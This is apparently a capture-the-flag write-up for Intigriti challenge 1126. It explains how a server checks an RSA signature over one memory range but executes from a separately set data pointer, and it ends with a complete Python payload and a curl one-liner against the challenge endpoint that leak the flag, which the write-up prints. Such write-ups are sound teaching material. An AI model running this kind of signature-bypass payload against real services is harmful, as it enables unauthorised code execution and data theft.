# Solving Intigriti Challenge 1126, “Super Fast Server” — a type-confusion bug hiding behind a…

- **Source URL:** https://medium.com/@neupanedipendra/solving-intigriti-challenge-1126-super-fast-server-a-type-confusion-bug-hiding-behind-a-7af8d76ba90c
- **Fetched from:** https://medium.com/feed/@neupanedipendra
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15047 (id 15047)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### **Solving Intigriti Challenge 1126, “Super Fast Server” — a type-confusion bug hiding behind a perfectly valid RSA signature**

Some challenges hand you a web app. Some hand you a binary and a prayer. Intigriti 1126 handed me a binary called superfastserver, a docs page full of "do this, don't do that" advice, and a live endpoint:

https://challenge-1126.challenges.intigriti.io/custom\_protocol

One line in the docs said not to run the server binary from the current working directory. I filed that away. Spoiler: it wasn’t the way in.

### First look: let the binary snitch on itself

strings is usually the fastest way to figure out what a challenge is about, and this one did not disappoint:

SUPER\_SECRET\_CHALLENGE\_AUTH\_CODE\_THAT\_CANT\_BE\_BRUTE\_FORCED\_1337\_INTIGRITI\_341465b5b427f6e7c2125b300a74a033

That’s the auth code, sitting in plain text at file offset 0x9660, right next to the HTTP status strings. The name insists it can't be brute forced. Sure. But I wasn't brute forcing anything — the binary was handed to me, and it carries its own secrets.

Connecting to the live endpoint and sending HELP returns three framed blobs: CODE, DATA and SIGN. The same bytes live in the binary at known offsets:

CODE = d\[0x89d9:0x8b65\]   396 bytes

DATA = d\[0x8b6e:0x8d16\] 424 bytes

SIGN = d\[0x8d1f:0x8e1f\] 256 bytes

Disassembling CODE reveals it's x86-64 machine code implementing a Brainfuck interpreter: > and \< move the tape pointer, +/- mutate a cell, . calls a function pointer, , reads input, and \[/\] loop. DATA is a Brainfuck program that just prints PONG. And SIGN is a 256-byte RSA signature over the whole thing.

So: signed interpreter, signed script, executes and prints PONG. Classic setup.

### The framing

Every command is a raw HTTP POST body shaped like this:

`b'w' + struct.pack('<I', len(data)) + cmd + data`
The connection opens with the auth code as raw bytes, no frame. After that you send commands (CODE, PING, DATA, SIGN, EXEC) and the server answers ACK\x00 for each one it accepts.

Replaying the HELP output in order works fine:

AUTH + CODE + DATA + SIGN + EXEC

→ PONG. The signature is real and the interpreter is legitimately signed. Nothing to see here… unless you look at *how* the check is done.

### The part that’s broken

My first instinct was the classic move: write my own machine code and sign it. Nope → NAKR. Fine, try modifying just the Brainfuck data. Also NAKR. Expected — the signature covers both blobs.

So I stopped attacking the crypto and started reading the verification logic. It decrypts SIGN with RSA (public exponent 0x10001, modulus is a hex string at 0x8f42 in the binary), gets a hash back, and compares it against:

SHA256(buffer\[code\_offset : code\_offset + code\_len + data\_len\])

Read that again. The verifier assumes DATA sits directly after CODE in memory. It never looks at the DATA pointer you sent. It just hashes an address range.

Then look at EXEC: it runs the interpreter using whatever DATA pointer was set by the *last* DATA command.

That’s the bug. The hash is computed over one thing, and the execution uses another.

### Getting around the signature without forging it

Here’s the nice part: I don’t need to forge anything. I need the bytes at CODE + code\_len to still be the original Brainfuck program when the verifier hashes them, while the pointer EXEC uses points at *my* bytes instead. Order of operations does all the work:

CODE   \<- signed interpreter

PING \<- original signed DATA, so the hash range is correct

DATA \<- my Brainfuck, this becomes the pointer EXEC uses

SIGN \<- original signature, unchanged

EXEC

PING writes the original DATA bytes back where the verifier expects them. Then my DATA command swaps the pointer. The verifier sees the original bytes and says yes. The executor uses mine. Two components, two different ideas of what "the data" means.

### What to actually run

The interpreter uses fs:\[0\] as its tape base. The . instruction calls through a function pointer that reads a byte from the tape. Move > enough times and you walk down to fs:-0x60 — which is where the flag lives.

\> \* 256        reach the flag bytes

.> \* 81 print one byte, move to the next

Pad with NULs to 424 bytes so the length looks normal. Full payload:

import struct, sys

A = b'SUPER\_SECRET\_CHALLENGE\_AUTH\_CODE\_THAT\_CANT\_BE\_BRUTE\_FORCED\_1337\_INTIGRITI\_341465b5b427f6e7c2125b300a74a033'

w = lambda c, d=b'': b'w' + struct.pack('\<I', len(d)) + c + d

```
d    = open('superfastserver','rb').read()
code = d[0x89d9:0x8b65]
bf   = d[0x8b6e:0x8d16]
sig  = d[0x8d1f:0x8e1f]
```
c  = b'>' \* 256 + b'.>' \* 81

c += b'\x00' \* (424 - len(c))

req = A + w(b'CODE', code) + w(b'PING', bf) + w(b'DATA', c) + w(b'SIGN', sig) + w(b'EXEC')

sys.stdout.buffer.write(req)

One-liner:

curl -sS https://challenge-1126.challenges.intigriti.io/custom\_protocol \

-H 'Content-Type: application/octet-stream' \

--data-binary @\<(python3 -c '

import struct,sys

A=b"SUPER\_SECRET\_CHALLENGE\_AUTH\_CODE\_THAT\_CANT\_BE\_BRUTE\_FORCED\_1337\_INTIGRITI\_341465b5b427f6e7c2125b300a74a033"

w=lambda c,d=b"": b"w"+struct.pack("\<I",len(d))+c+d

d=open("superfastserver","rb").read()

code=d\[0x89d9:0x8b65\]; bf=d\[0x8b6e:0x8d16\]; sig=d\[0x8d1f:0x8e1f\]

c=b">"\*256 + b".>"\*81

c+=b"\x00"\*(424-len(c))

sys.stdout.buffer.write(A+w(b"CODE",code)+w(b"PING",bf)+w(b"DATA",c)+w(b"SIGN",sig)+w(b"EXEC"))

') | strings

### Flag

`INTIGRITI{4c0532a9-f169-4a5d-ae02-a8b0671d2b07}`
The response prefix is ACK\x00ACK\x00PONGACK\x00ACK\x00, followed by the flag. And here's my favorite detail as a sanity check: drop the PING step and you get NAKR. That's how you know you actually hit the bug instead of getting lucky.

### Takeaway

When a signature check looks solid, don’t attack the crypto first — find out *exactly what bytes* it hashes, and compare that to what the code actually executes. Signed does not mean consistent. A valid signature over the wrong range is just a very official-looking lie.
